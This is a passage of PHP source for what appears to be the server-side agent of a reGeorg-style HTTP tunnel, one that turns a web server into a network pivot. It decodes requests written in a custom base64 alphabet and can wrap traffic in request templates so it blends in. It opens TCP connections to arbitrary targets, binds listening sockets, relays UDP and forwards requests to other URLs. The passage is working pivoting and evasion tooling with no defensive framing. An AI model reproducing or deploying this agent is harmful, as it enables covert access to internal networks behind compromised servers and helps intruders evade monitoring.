    if ($h["count"] < 1 || $h["count"] > MAX_UDP_REASSEMBLY_FRAGMENTS || $h["index"] >= $h["count"] || $h["total"] > UDPMAXSIZE || strlen($data) > $h["total"] || strlen($data) > UDPMAXSIZE) {
        return array(false, "");
    }
    if ($h["count"] > 1 && strlen($data) === 0) {
        return array(false, "");
    }
    $id = strval($h["id"]);
    if (!isset($buffers[$id])) {
        if (count($buffers) >= MAX_UDP_REASSEMBLY_SETS) {
            return array(false, "");
        }
        $buffers[$id] = array("count" => $h["count"], "total" => $h["total"], "size" => 0, "created" => $now, "chunks" => array());
    }
    if ($buffers[$id]["count"] != $h["count"] || $buffers[$id]["total"] != $h["total"]) {
        unset($buffers[$id]);
        return array(false, "");
    }
    if (isset($buffers[$id]["chunks"][$h["index"]])) {
        $buffers[$id]["size"] -= strlen($buffers[$id]["chunks"][$h["index"]]);
    }
    $buffers[$id]["size"] += strlen($data);
    if ($buffers[$id]["size"] > $h["total"] || $buffers[$id]["size"] > UDPMAXSIZE) {
        unset($buffers[$id]);
        return array(false, "");
    }
    $buffers[$id]["chunks"][$h["index"]] = $data;
    if (count($buffers[$id]["chunks"]) != $h["count"]) {
        return array(false, "");
    }
    $data = "";
    for ($i = 0; $i < $h["count"]; $i++) {
        if (!isset($buffers[$id]["chunks"][$i])) {
            return array(false, "");
        }
        $data .= $buffers[$id]["chunks"][$i];
    }
    unset($buffers[$id]);
    if (strlen($data) != $h["total"]) {
        return array(false, "");
    }
    return array(true, $data);
}

$DATA          = 1;
$CMD           = 2;
$MARK          = 3;
$STATUS        = 4;
$ERROR         = 5;
$IP            = 6;
$PORT          = 7;
$REDIRECTURL   = 8;
$FORCEREDIRECT = 9;
$UDPFRAG       = 10;
$DATACOMP      = 11;
$READBUFOPT    = 12;
$MAXREADOPT    = 13;
$UDPFRAGOPT    = 14;
$HALFCLOSEOPT  = 15;
$CLIENTCOMPOPT = 16;
$SERVERCOMPOPT = 17;
$CLIENTLIMITOPT = 18;
$SERVERLIMITOPT = 19;
$UDPTIMEOUTOPT = 20;
$MODEOPT        = 21;
$MODES          = 22;

function roger_bool_setting($value, $default) {
    if ($value === null || $value === "") {
        return $default;
    }
    return $value === "1" || strtolower($value) === "true";
}

function roger_int_setting($value, $default) {
    if ($value === null || $value === "" || !is_numeric($value)) {
        return $default;
    }
    $value = intval($value);
    return $value > 0 ? $value : $default;
}

function roger_bounded_int_setting($value, $default, $maximum) {
    $value = roger_int_setting($value, $default);
    return $value <= $maximum ? $value : $default;
}

function roger_udp_fragment_setting($value, $default) {
    $value = roger_int_setting($value, $default);
    return $value >= MIN_UDP_FRAGMENT_SIZE && $value <= MAX_UDP_FRAGMENT_SIZE ? $value : $default;
}

function roger_normalize_settings($settings) {
    if ($settings["readbuf"] > $settings["maxread"]) {
        $settings["readbuf"] = $settings["maxread"];
    }
    if ($settings["udpfrag"] > UDPMAXSIZE) {
        $settings["udpfrag"] = UDPMAXSIZE;
    }
    return $settings;
}

function roger_compression_setting($value, $default) {
    if ($value === null || $value === "") {
        return $default;
    }
    $value = strtolower($value);
    return ($value === "dynamic" || $value === "optimal" || $value === "smart") ? $value : $default;
}

function roger_mode_setting($value, $default) {
    if ($value === null || $value === "") {
        return $default;
    }
    $value = strtolower($value);
    return ($value === "classic" || $value === "half" || $value === "full") ? $value : $default;
}

function roger_redirect_mode_allowed($info) {
    global $MODEOPT;
    if (!isset($info[$MODEOPT]) || $info[$MODEOPT] === "") {
        return true;
    }
    return strtolower(trim($info[$MODEOPT])) === "classic";
}

function roger_send_classic_info($info, $en, $de) {
    echo strtr(base64_encode(blv_encode($info, "optimal", 1024)), $en, $de);
}

function roger_relay_classic_request($info, $requestDataHead, $requestDataTail, $en, $de) {
    global $REDIRECTURL, $FORCEREDIRECT, $STATUS, $ERROR;

    if (!roger_redirect_mode_allowed($info)) {
        roger_send_classic_info(array(
            $STATUS => "FAIL",
            $ERROR => "Redirection is supported in classic mode only",
        ), $en, $de);
        return true;
    }

    $redirectUrl = $info[$REDIRECTURL];
    if (!is_string($redirectUrl) || filter_var($redirectUrl, FILTER_VALIDATE_URL) === false) {
        roger_send_classic_info(array(
            $STATUS => "FAIL",
            $ERROR => "Invalid redirect URL",
        ), $en, $de);
        return true;
    }
    $scheme = strtolower((string)parse_url($redirectUrl, PHP_URL_SCHEME));
    if ($scheme !== "http" && $scheme !== "https") {
        roger_send_classic_info(array(
            $STATUS => "FAIL",
            $ERROR => "Redirect URL must use HTTP or HTTPS",
        ), $en, $de);
        return true;
    }

    $forceRedirect = isset($info[$FORCEREDIRECT]) && strtoupper($info[$FORCEREDIRECT]) === "TRUE";
    $redirectHost = (string)parse_url($redirectUrl, PHP_URL_HOST);
    $redirectIp = gethostbyname($redirectHost);
    $serverIp = isset($_SERVER["SERVER_ADDR"]) ? $_SERVER["SERVER_ADDR"] : "";
    if (!$forceRedirect && ($redirectHost === "localhost" || $redirectIp === "127.0.0.1" || ($serverIp !== "" && $redirectIp === $serverIp))) {
        return false;
    }

    unset($info[$REDIRECTURL]);
    unset($info[$FORCEREDIRECT]);
    $encoded = strtr(base64_encode(blv_encode($info, "optimal", 1024)), $en, $de);
    $body = $requestDataHead . $encoded . $requestDataTail;

    $headers = array();
    if (function_exists("getallheaders")) {
        $incomingHeaders = getallheaders();
        foreach ($incomingHeaders as $name => $value) {
            $lower = strtolower($name);
            if (in_array($lower, array("connection", "content-length", "host", "keep-alive", "proxy-connection", "te", "trailer", "transfer-encoding", "upgrade"), true)) {
                continue;
            }
            $headers[] = $name . ": " . $value;
        }
    }
    $headers[] = "Content-Length: " . strlen($body);

    $context = stream_context_create(array(
        "http" => array(
            "method" => isset($_SERVER["REQUEST_METHOD"]) ? $_SERVER["REQUEST_METHOD"] : "POST",
            "header" => implode("\r\n", $headers),
            "content" => $body,
            "ignore_errors" => true,
            "follow_location" => 0,
            "timeout" => 30,
        ),
    ));
    $handle = @fopen($redirectUrl, "rb", false, $context);
    $responseBody = $handle === false ? false : stream_get_contents($handle, MAX_REDIRECT_BODY_SIZE + 1);
    if (is_resource($handle)) {
        fclose($handle);
    }
    if ($responseBody === false) {
        $lastError = error_get_last();
        $message = is_array($lastError) && isset($lastError["message"]) ? $lastError["message"] : "Redirect request failed";
        roger_send_classic_info(array($STATUS => "FAIL", $ERROR => $message), $en, $de);
        return true;
    }
    if (strlen($responseBody) > MAX_REDIRECT_BODY_SIZE) {
        roger_send_classic_info(array($STATUS => "FAIL", $ERROR => "Redirect response exceeds " . MAX_REDIRECT_BODY_SIZE . " bytes"), $en, $de);
        return true;
    }

    if (isset($http_response_header) && is_array($http_response_header)) {
        foreach ($http_response_header as $index => $headerLine) {
            if ($index === 0) {
                if (preg_match('/\s([0-9]{3})\s/', $headerLine, $matches)) {
                    http_response_code((int)$matches[1]);
                }
                continue;
            }
            $name = strtolower(trim(strtok($headerLine, ':')));
            if (in_array($name, array("connection", "content-length", "keep-alive", "proxy-connection", "te", "trailer", "transfer-encoding", "upgrade"), true)) {
                continue;
            }
            header($headerLine, false);
        }
    }
    echo $responseBody;
    return true;
}

function roger_settings_file($settingsKey) {
    return roger_state_file($settingsKey, "settings");
}

function roger_load_settings_values($settingsKey) {
    $stored = roger_file_get(roger_settings_file($settingsKey), "");
    if ($stored !== "") {
        $settings = @unserialize($stored);
        if (is_array($settings)) {
            return $settings;
        }
    }
    return array();
}

function roger_save_settings_values($settingsKey, $settings) {
    roger_file_put(roger_settings_file($settingsKey), serialize($settings));
}

function roger_session_settings($settingsKey) {
    $settings = roger_load_settings_values($settingsKey);
    return roger_normalize_settings(array(
        "readbuf" => roger_bounded_int_setting(isset($settings["readbuf"]) ? $settings["readbuf"] : null, READBUF, MAX_READ_BUFFER_SIZE),
        "maxread" => roger_bounded_int_setting(isset($settings["maxread"]) ? $settings["maxread"] : null, MAXREADSIZE, MAX_READ_SIZE),
        "udpfrag" => roger_udp_fragment_setting(isset($settings["udpfrag"]) ? $settings["udpfrag"] : null, UDPFRAGSIZE),
        "halfclose" => roger_bool_setting(isset($settings["halfclose"]) ? $settings["halfclose"] : null, HALF_CLOSE_MODE),
        "servercomp" => roger_compression_setting(isset($settings["servercomp"]) ? $settings["servercomp"] : null, "optimal"),
        "serverlimit" => roger_bounded_int_setting(isset($settings["serverlimit"]) ? $settings["serverlimit"] : null, 1024, MAX_RAW_DATA_SIZE),
        "udptimeout" => roger_int_setting(isset($settings["udptimeout"]) ? $settings["udptimeout"] : null, UDP_IDLE_TIMEOUT),
        "mode" => roger_mode_setting(isset($settings["mode"]) ? $settings["mode"] : null, "classic"),
    ));
}

function roger_settings_from_info($info) {
    global $READBUFOPT, $MAXREADOPT, $UDPFRAGOPT, $HALFCLOSEOPT, $SERVERCOMPOPT, $SERVERLIMITOPT, $UDPTIMEOUTOPT, $MODEOPT;
    return roger_normalize_settings(array(
        "readbuf" => roger_bounded_int_setting(isset($info[$READBUFOPT]) ? $info[$READBUFOPT] : null, READBUF, MAX_READ_BUFFER_SIZE),
        "maxread" => roger_bounded_int_setting(isset($info[$MAXREADOPT]) ? $info[$MAXREADOPT] : null, MAXREADSIZE, MAX_READ_SIZE),
        "udpfrag" => roger_udp_fragment_setting(isset($info[$UDPFRAGOPT]) ? $info[$UDPFRAGOPT] : null, UDPFRAGSIZE),
        "halfclose" => roger_bool_setting(isset($info[$HALFCLOSEOPT]) ? $info[$HALFCLOSEOPT] : null, HALF_CLOSE_MODE),
        "servercomp" => roger_compression_setting(isset($info[$SERVERCOMPOPT]) ? $info[$SERVERCOMPOPT] : null, "optimal"),
        "serverlimit" => roger_bounded_int_setting(isset($info[$SERVERLIMITOPT]) ? $info[$SERVERLIMITOPT] : null, 1024, MAX_RAW_DATA_SIZE),
        "udptimeout" => roger_int_setting(isset($info[$UDPTIMEOUTOPT]) ? $info[$UDPTIMEOUTOPT] : null, UDP_IDLE_TIMEOUT),
        "mode" => roger_mode_setting(isset($info[$MODEOPT]) ? $info[$MODEOPT] : null, "classic"),
    ));
}

function roger_update_settings_from_info($current, $info) {
    global $READBUFOPT, $MAXREADOPT, $UDPFRAGOPT, $HALFCLOSEOPT, $SERVERCOMPOPT, $SERVERLIMITOPT, $UDPTIMEOUTOPT, $MODEOPT;
    $updated = $current;
    if (isset($info[$READBUFOPT])) {
        $updated["readbuf"] = roger_bounded_int_setting($info[$READBUFOPT], $updated["readbuf"], MAX_READ_BUFFER_SIZE);
    }
    if (isset($info[$MAXREADOPT])) {
        $updated["maxread"] = roger_bounded_int_setting($info[$MAXREADOPT], $updated["maxread"], MAX_READ_SIZE);
    }
    if (isset($info[$UDPFRAGOPT])) {
        $updated["udpfrag"] = roger_udp_fragment_setting($info[$UDPFRAGOPT], $updated["udpfrag"]);
    }
    if (isset($info[$HALFCLOSEOPT])) {
        $updated["halfclose"] = roger_bool_setting($info[$HALFCLOSEOPT], $updated["halfclose"]);
    }
    if (isset($info[$SERVERCOMPOPT])) {
        $updated["servercomp"] = roger_compression_setting($info[$SERVERCOMPOPT], $updated["servercomp"]);
    }
    if (isset($info[$SERVERLIMITOPT])) {
        $updated["serverlimit"] = roger_bounded_int_setting($info[$SERVERLIMITOPT], $updated["serverlimit"], MAX_RAW_DATA_SIZE);
    }
    if (isset($info[$UDPTIMEOUTOPT])) {
        $updated["udptimeout"] = roger_int_setting($info[$UDPTIMEOUTOPT], $updated["udptimeout"]);
    }
    if (isset($info[$MODEOPT])) {
        $updated["mode"] = roger_mode_setting($info[$MODEOPT], $updated["mode"]);
    }
    return roger_normalize_settings($updated);
}

$en = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
$de = "BASE64 CHARSLIST";

$input = fopen("php://input", "rb");
$post_data = $input === false ? "" : stream_get_contents($input, MAX_HTTP_BODY_SIZE + 1);
if (is_resource($input)) {
    fclose($input);
}
if (strlen($post_data) > MAX_HTTP_BODY_SIZE) {
    http_response_code(413);
    exit;
}
$requestDataHead = "";
$requestDataTail = "";
if (USE_REQUEST_TEMPLATE == 1 && strlen($post_data) > 0) {
    if (strlen($post_data) < START_INDEX + END_INDEX) {
        http_response_code(400);
        exit;
    }
    $requestDataHead = substr($post_data, 0, START_INDEX);
    $requestDataTail = END_INDEX > 0 ? substr($post_data, -END_INDEX) : "";
    $post_data = substr($post_data, START_INDEX);
    if (END_INDEX > 0) {
        $post_data = substr($post_data, 0, -END_INDEX);
    }
}
try {
    $decoded_body = base64_decode(strtr($post_data, $de, $en), true);
    if ($decoded_body === false) {
        throw new Exception("invalid base64 body");
    }
    $info = blv_decode($decoded_body);
} catch (Exception $e) {
    http_response_code(400);
    exit;
}
$rinfo = array();
$sayhello = false;
$streamingResponse = false;
$responseSettings = roger_settings_from_info($info);

if (isset($info[$REDIRECTURL]) && $info[$REDIRECTURL] !== "") {
    if (roger_relay_classic_request($info, $requestDataHead, $requestDataTail, $en, $de)) {
        exit;
    }
}

$mark = $info[$MARK];
$cmd = $info[$CMD];

$registry = roger_session_registry_data(roger_session_registry_file($mark));
$generation = $registry["mark"] === $mark ? $registry["generation"] : "";
extract(roger_session_paths($mark, $generation), EXTR_OVERWRITE);

if ($cmd !== "CONNECT" && $cmd !== "BIND" && $cmd !== "UDP") {
    roger_touch_session($mark, $generation);
}
roger_cleanup_expired_sessions(TCP_IDLE_TIMEOUT);

switch($cmd){
    case "CAPS":
        {
            $rinfo[$STATUS] = 'OK';
            $rinfo[$MODES] = 'classic,half';
        }
        break;
    case "PROBE":
        {
            $rinfo[$STATUS] = 'OK';
        }
        break;
    case "UPDATE_SETTINGS":
        {
            if ($registry["mark"] !== $mark) {
                $rinfo[$STATUS] = 'FAIL';
                $rinfo[$ERROR] = 'Session is closed';
                break;
            }
            $stateLock = roger_lock_acquire($lockfile);
            $currentRegistry = roger_session_registry_data(roger_session_registry_file($mark));
            if (roger_registry_matches($currentRegistry, $mark, $generation) && file_exists(roger_settings_file($settings))) {
                $current = roger_load_settings_values($settings);
                $updated = roger_update_settings_from_info($current, $info);
                roger_save_settings_values($settings, $updated);
                $rinfo[$STATUS] = 'OK';
            } else {
                $rinfo[$STATUS] = 'FAIL';
                $rinfo[$ERROR] = 'Session is closed';
            }
            roger_lock_release($stateLock);
        }
        break;
    case "CONNECT":
        {
            $reservation = roger_reserve_session($mark, MAX_SERVER_SESSIONS, TCP_IDLE_TIMEOUT);
            if ($reservation === false) {
                $rinfo[$STATUS] = 'FAIL';
                $rinfo[$ERROR] = 'Session mark already in use or server session limit reached';
                break;
            }
            $reservationToken = $reservation["token"];
            $generation = $reservation["generation"];
            extract(roger_session_paths($mark, $generation), EXTR_OVERWRITE);
            $sessionSettings = roger_settings_from_info($info);
            roger_save_settings_values($settings, $sessionSettings);
            $sessionReadbuf = $sessionSettings["readbuf"];
            $sessionMaxread = $sessionSettings["maxread"];
            $sessionHalfClose = $sessionSettings["halfclose"];
            set_time_limit(0);
            $target = $info[$IP];
            $port = (int) $info[$PORT];
            $res = @stream_socket_client("tcp://" . roger_format_peer($target, $port), $errno, $errstr, 3, STREAM_CLIENT_CONNECT);
            if ($res === false)
            {
                roger_remove_reserved_session_files($mark, $reservationToken, $generation);
                $rinfo[$STATUS] = 'FAIL';
                $rinfo[$ERROR] = 'Failed connecting to target';
                break;
            }

            stream_set_blocking($res, false);
            ignore_user_abort(true);
            $stateLock = roger_lock_acquire($lockfile);
            $currentRegistry = roger_session_registry_data(roger_session_registry_file($mark));
            if (!roger_registry_matches($currentRegistry, $mark, $generation, $reservationToken)) {
                roger_lock_release($stateLock);
                fclose($res);
                $rinfo[$STATUS] = 'FAIL';
                $rinfo[$ERROR] = 'Session setup cancelled';
                break;
            }
            roger_file_clear($readfile);
            roger_file_clear($eoffile);
            roger_file_clear($tcpwritefile);
            roger_file_put_bool_unlocked($runfile, true);
            roger_file_put_unlocked($commandfile, "CONNECT");
            roger_file_put_unlocked($peerfile, "");
            roger_file_put_bool_unlocked($shutdownfile, false);
            roger_file_put_bool_unlocked($shutdownackfile, false);
            roger_file_put_bool_unlocked($remoteeoffile, false);
            roger_file_put_bool_unlocked($remoteeofsentfile, false);
            roger_control_save_unlocked($controlfile, true, "CONNECT", "", false, false, $sessionHalfClose);
            roger_lock_release($stateLock);

            while (true)
            {
                $stateLock = roger_lock_acquire($lockfile);
                $currentRegistry = roger_session_registry_data(roger_session_registry_file($mark));
                if (!roger_registry_matches($currentRegistry, $mark, $generation)) {
                    roger_lock_release($stateLock);
                    break;
                }
                $running = roger_file_bool_unlocked($runfile);
                $shutdownWrite = roger_file_take_bool_unlocked($shutdownfile);
                $remoteEof = roger_file_bool_unlocked($remoteeoffile);
                $writeBuff = roger_file_take_unlocked($tcpwritefile);
                $hasWrite = $writeBuff != "";
                roger_lock_release($stateLock);
                if (!$running && !$hasWrite) {
                    break;
                }
                if (!$hasWrite) {
                    usleep(50000);
                }

                $readBuff = "";
                if ($writeBuff != "") roger_touch_session($mark, $generation);
                if ($writeBuff != "" && roger_write_all($res, $writeBuff) === false) {
                    $stateLock = roger_lock_acquire($lockfile);
                    roger_file_put_bool_unlocked($runfile, false);
                    roger_control_update_unlocked($controlfile, array("run" => false));
                    roger_lock_release($stateLock);
                    return;
                }
                if ($shutdownWrite) {
                    if (roger_drain_pending_tcp_before_shutdown($res, $tcpwritefile, $lockfile) === false) {
                        $stateLock = roger_lock_acquire($lockfile);
                        roger_file_put_bool_unlocked($runfile, false);
                        roger_control_update_unlocked($controlfile, array("run" => false));
                        roger_lock_release($stateLock);
                        return;
                    }
                    stream_socket_shutdown($res, STREAM_SHUT_WR);
                    $stateLock = roger_lock_acquire($lockfile);
                    roger_file_put_bool_unlocked($shutdownackfile, true);
                    roger_lock_release($stateLock);
                }
                stream_set_blocking($res, false);
                $markRemoteEof = false;
                if (!$remoteEof) {
                    $readResult = roger_read_tcp_bounded($res, $readfile, $lockfile, $sessionReadbuf, $sessionMaxread);
                    if ($readResult === false)
                    {
                        $stateLock = roger_lock_acquire($lockfile);
                        roger_file_put_bool_unlocked($runfile, false);
                        roger_control_update_unlocked($controlfile, array("run" => false));
                        roger_lock_release($stateLock);
                        return;
                    }
                    $readBuff = $readResult;
                    if ($readBuff !== "") {
                        roger_touch_session($mark, $generation);
                    }
                    if (feof($res)) {
                        $markRemoteEof = true;
                    }
                }
                if (strlen($readBuff) > 0 || $markRemoteEof){
                    $stateLock = roger_lock_acquire($lockfile);
                    if (strlen($readBuff) > 0) {
                        roger_file_append_limit_unlocked($readfile, $readBuff, $sessionMaxread);
                    }
                    $deferFullClose = $markRemoteEof && !$sessionHalfClose && strlen($readBuff) == 0 && $hasWrite;
	                    if ($markRemoteEof && !$deferFullClose) {
	                        roger_file_append_unlocked($eoffile, "1");
	                        roger_file_put_bool_unlocked($remoteeoffile, true);
	                        roger_control_update_unlocked($controlfile, array("remote_eof" => true));
	                        if (!$sessionHalfClose) {
	                            roger_file_put_bool_unlocked($runfile, false);
	                            roger_control_update_unlocked($controlfile, array("run" => false));
	                        }
	                    }
                    roger_lock_release($stateLock);
                }
            }
            fclose($res);
        }
            @header_remove('set-cookie');
        break;
    case "BIND":
        {
            $reservation = roger_reserve_session($mark, MAX_SERVER_SESSIONS, TCP_IDLE_TIMEOUT);
            if ($reservation === false) {
                $rinfo[$STATUS] = 'FAIL';
                $rinfo[$ERROR] = 'Session mark already in use or server session limit reached';
                break;
            }
            $reservationToken = $reservation["token"];
            $generation = $reservation["generation"];
            extract(roger_session_paths($mark, $generation), EXTR_OVERWRITE);
            $sessionSettings = roger_settings_from_info($info);
            roger_save_settings_values($settings, $sessionSettings);
            $sessionReadbuf = $sessionSettings["readbuf"];
            $sessionMaxread = $sessionSettings["maxread"];
            $sessionHalfClose = $sessionSettings["halfclose"];
            set_time_limit(0);
            $address = $info[$IP];
            $port = $info[$PORT];
            
            $server_socket = stream_socket_server("tcp://" . roger_format_peer($address, $port), $errno, $errstr);
            if (!$server_socket) {
               roger_remove_reserved_session_files($mark, $reservationToken, $generation);
               $rinfo[$STATUS] = 'FAIL';
               $rinfo[$ERROR] = "Could not create socket|CODE:" . $errno . "|MSG:" . $errstr;
               break;
            }
            ignore_user_abort(true);
            $stateLock = roger_lock_acquire($lockfile);
            $currentRegistry = roger_session_registry_data(roger_session_registry_file($mark));
            if (!roger_registry_matches($currentRegistry, $mark, $generation, $reservationToken)) {
                roger_lock_release($stateLock);
                fclose($server_socket);
                $rinfo[$STATUS] = 'FAIL';
                $rinfo[$ERROR] = 'Session setup cancelled';
                break;
            }
            roger_file_clear($readfile);
            roger_file_clear($eoffile);
            roger_file_clear($tcpwritefile);
            roger_file_put_bool_unlocked($runfile, true);
            roger_file_put_unlocked($commandfile, "BIND");
            roger_file_put_unlocked($peerfile, "");
            roger_file_put_bool_unlocked($shutdownfile, false);
            roger_file_put_bool_unlocked($shutdownackfile, false);
            roger_file_put_bool_unlocked($remoteeoffile, false);
            roger_file_put_bool_unlocked($remoteeofsentfile, false);
            roger_control_save_unlocked($controlfile, true, "BIND", "", false, false, $sessionHalfClose);
            roger_lock_release($stateLock);

            $client_socket = false;
            while (true) {
                $stateLock = roger_lock_acquire($lockfile);
                $currentRegistry = roger_session_registry_data(roger_session_registry_file($mark));
                if (!roger_registry_matches($currentRegistry, $mark, $generation)) {
                    roger_lock_release($stateLock);
                    break;
                }
                $running = roger_file_bool_unlocked($runfile);
                roger_lock_release($stateLock);
                if (!$running && !$hasWrite) {
                    break;
                }
                $client_socket = @stream_socket_accept($server_socket, 1);
                if ($client_socket !== false) {
                    break;
                }
            }
            if ($client_socket === false) {
                fclose($server_socket);
                $rinfo[$STATUS] = 'FAIL';
                $rinfo[$ERROR] = "BIND listener cancelled";
                break;
            }
            stream_set_blocking($client_socket, false);
            $client_ip = stream_socket_get_name($client_socket, true);

            $stateLock = roger_lock_acquire($lockfile);
            $currentRegistry = roger_session_registry_data(roger_session_registry_file($mark));
            $running = roger_registry_matches($currentRegistry, $mark, $generation) && roger_file_bool_unlocked($runfile);
            if (!$running) {
                roger_lock_release($stateLock);
                fclose($client_socket);
                fclose($server_socket);
                $rinfo[$STATUS] = 'FAIL';
                $rinfo[$ERROR] = "BIND listener cancelled";
                break;
            }
            roger_file_put_unlocked($peerfile, $client_ip);
            roger_control_save_unlocked($controlfile, true, "BIND", $client_ip, false, false, $sessionHalfClose);
            roger_lock_release($stateLock);

            while (true) {
                $stateLock = roger_lock_acquire($lockfile);
                $currentRegistry = roger_session_registry_data(roger_session_registry_file($mark));
                if (!roger_registry_matches($currentRegistry, $mark, $generation)) {
                    roger_lock_release($stateLock);
                    break;
                }
                $running = roger_file_bool_unlocked($runfile);
                $shutdownWrite = roger_file_take_bool_unlocked($shutdownfile);
                $remoteEof = roger_file_bool_unlocked($remoteeoffile);
                $writeBuff = roger_file_take_unlocked($tcpwritefile);
                $hasWrite = $writeBuff != "";
                roger_lock_release($stateLock);
                if (!$running && !$hasWrite) {
                    break;
                }

                if (!$remoteEof && feof($client_socket)) {
                    $stateLock = roger_lock_acquire($lockfile);
                    if ($sessionHalfClose) {
                        roger_file_put_bool_unlocked($remoteeoffile, true);
                        roger_control_update_unlocked($controlfile, array("remote_eof" => true));
                    } else {
                        roger_file_put_bool_unlocked($runfile, false);
                        roger_control_update_unlocked($controlfile, array("run" => false));
                    }
                    if (!$sessionHalfClose) {
                        roger_lock_release($stateLock);
                        break;
                    }
                    $remoteEof = true;
                    roger_lock_release($stateLock);
                }
                if (!$hasWrite) {
                    usleep(50000);
                }
        
                $readBuff = "";
                if ($writeBuff != "") roger_touch_session($mark, $generation);
                if ($writeBuff != "" && roger_write_all($client_socket, $writeBuff) === false) {
                    $stateLock = roger_lock_acquire($lockfile);
                    roger_file_put_bool_unlocked($runfile, false);
                    roger_control_update_unlocked($controlfile, array("run" => false));
                    roger_lock_release($stateLock);
                    break;
                }
                if ($shutdownWrite) {
                    if (roger_drain_pending_tcp_before_shutdown($client_socket, $tcpwritefile, $lockfile) === false) {
                        $stateLock = roger_lock_acquire($lockfile);
                        roger_file_put_bool_unlocked($runfile, false);
                        roger_control_update_unlocked($controlfile, array("run" => false));
                        roger_lock_release($stateLock);
                        break;
                    }
                    stream_socket_shutdown($client_socket, STREAM_SHUT_WR);
                    $stateLock = roger_lock_acquire($lockfile);
                    roger_file_put_bool_unlocked($shutdownackfile, true);
                    roger_lock_release($stateLock);
                }
                $markRemoteEof = false;
                if (!$remoteEof) {
                    $readResult = roger_read_tcp_bounded($client_socket, $readfile, $lockfile, $sessionReadbuf, $sessionMaxread);
                    if ($readResult === false)
                    {
                        $stateLock = roger_lock_acquire($lockfile);
                        roger_file_put_bool_unlocked($runfile, false);
                        roger_control_update_unlocked($controlfile, array("run" => false));
                        roger_lock_release($stateLock);
                    }
                    else
                    {
                        $readBuff = $readResult;
                        if ($readBuff !== "") {
                            roger_touch_session($mark, $generation);
                        }
                    }
                    if (feof($client_socket)) {
                        $markRemoteEof = true;
                    }
                }
                if (strlen($readBuff) > 0 || $markRemoteEof){
                    $stateLock = roger_lock_acquire($lockfile);
                    if (strlen($readBuff) > 0) {
                        roger_file_append_limit_unlocked($readfile, $readBuff, $sessionMaxread);
                    }
                    $deferFullClose = $markRemoteEof && !$sessionHalfClose && strlen($readBuff) == 0 && $hasWrite;
                    if ($markRemoteEof && !$deferFullClose) {
                        roger_file_append_unlocked($eoffile, "1");
                        roger_file_put_bool_unlocked($remoteeoffile, true);
                        roger_control_update_unlocked($controlfile, array("remote_eof" => true));
                        if (!$sessionHalfClose && strlen($readBuff) == 0) {
                            roger_file_put_bool_unlocked($runfile, false);
                            roger_control_update_unlocked($controlfile, array("run" => false));
                        }
                    }
                    roger_lock_release($stateLock);
                }
            }
    
            $stateLock = roger_lock_acquire($lockfile);
            roger_file_clear($tcpwritefile);
            roger_file_clear($runfile);
            roger_file_clear($shutdownfile);
            roger_file_clear($shutdownackfile);
            if (!$sessionHalfClose) {
                roger_file_clear($readfile);
                roger_file_clear($eoffile);
                roger_file_clear($commandfile);
                roger_file_clear($peerfile);
                roger_file_clear($remoteeoffile);
                roger_file_clear($remoteeofsentfile);
                roger_file_clear($controlfile);
            } else {
                roger_control_update_unlocked($controlfile, array("run" => false));
            }
            roger_lock_release($stateLock);
            fclose($client_socket);
            fclose($server_socket);
        }
        @header_remove('set-cookie');
        break;
    case "UDP":
        {
            $reservation = roger_reserve_session($mark, MAX_SERVER_SESSIONS, TCP_IDLE_TIMEOUT);
            if ($reservation === false) {
                $rinfo[$STATUS] = 'FAIL';
                $rinfo[$ERROR] = 'Session mark already in use or server session limit reached';
                break;
            }
            $reservationToken = $reservation["token"];
            $generation = $reservation["generation"];
            extract(roger_session_paths($mark, $generation), EXTR_OVERWRITE);
            $sessionSettings = roger_settings_from_info($info);
            roger_save_settings_values($settings, $sessionSettings);
            $sessionMaxread = $sessionSettings["maxread"];
            $sessionUdpfrag = $sessionSettings["udpfrag"];
            $sessionUdpTimeout = $sessionSettings["udptimeout"];
            set_time_limit(0);
            $address = $info[$IP];
            $port = $info[$PORT];
            $socket = stream_socket_server("udp://" . roger_format_peer($address, $port), $errno, $errstr, STREAM_SERVER_BIND);
            if ($socket === false) 
            {
                roger_remove_reserved_session_files($mark, $reservationToken, $generation);
                $rinfo[$STATUS] = 'FAIL';
                $rinfo[$ERROR] = "Could not create socket|CODE:" . $errno . "|MSG:" . $errstr;
                break;
            }

            stream_set_blocking($socket, false);
            ignore_user_abort(true);

            $stateLock = roger_lock_acquire($lockfile);
            $currentRegistry = roger_session_registry_data(roger_session_registry_file($mark));
            if (!roger_registry_matches($currentRegistry, $mark, $generation, $reservationToken)) {
                roger_lock_release($stateLock);
                fclose($socket);
                $rinfo[$STATUS] = 'FAIL';
                $rinfo[$ERROR] = 'Session setup cancelled';
                break;
            }
            roger_file_put_bool_unlocked($runfile, true);
            roger_file_put_unlocked($commandfile, "UDP");
            roger_file_put_unlocked($peerfile, "");
            roger_file_clear($udpwritefile);
            roger_file_clear($udppacketfile);
            roger_file_clear($udpinfile);
            roger_file_put_unlocked($udppeerfile, "");
            roger_file_put_unlocked($udpactivityfile, strval(time()));
            roger_control_save_unlocked($controlfile, true, "UDP", "", false, false, false);
            roger_lock_release($stateLock);

            while (true)
            {
                $stateLock = roger_lock_acquire($lockfile);
                $currentRegistry = roger_session_registry_data(roger_session_registry_file($mark));
                if (!roger_registry_matches($currentRegistry, $mark, $generation)) {
                    roger_lock_release($stateLock);
                    break;
                }
                $running = roger_file_bool_unlocked($runfile);
                $writePacket = roger_udp_queue_take_unlocked($udpwritefile);
                $hasWrite = $writePacket !== null;
                $writePeer = $hasWrite ? $writePacket["peer"] : "";
                $lastActivity = intval(roger_file_get_unlocked($udpactivityfile, strval(time())));
                $writeBuff = $hasWrite ? $writePacket["data"] : "";
                roger_lock_release($stateLock);
                if (!$running) {
                    break;
                }
                if (time() - $lastActivity > $sessionUdpTimeout) {
                    $stateLock = roger_lock_acquire($lockfile);
                    roger_file_put_bool_unlocked($runfile, false);
                    roger_control_update_unlocked($controlfile, array("run" => false));
                    roger_lock_release($stateLock);
                    break;
                }
                if (!$hasWrite) {
                    usleep(50000);
                }

                $readBuff = "";
                if ($hasWrite)
                {
                    roger_touch_session($mark, $generation);
                    stream_set_blocking($socket, false);
                    $i = stream_socket_sendto($socket, $writeBuff, 0, $writePeer);
                    if($i === false)
                    {
                        $stateLock = roger_lock_acquire($lockfile);
                        roger_file_put_bool_unlocked($runfile, false);
                        roger_control_update_unlocked($controlfile, array("run" => false));
                        roger_lock_release($stateLock);
                        return;
                    }
                    $stateLock = roger_lock_acquire($lockfile);
                    roger_file_put_unlocked($udpactivityfile, strval(time()));
                    roger_lock_release($stateLock);
                }
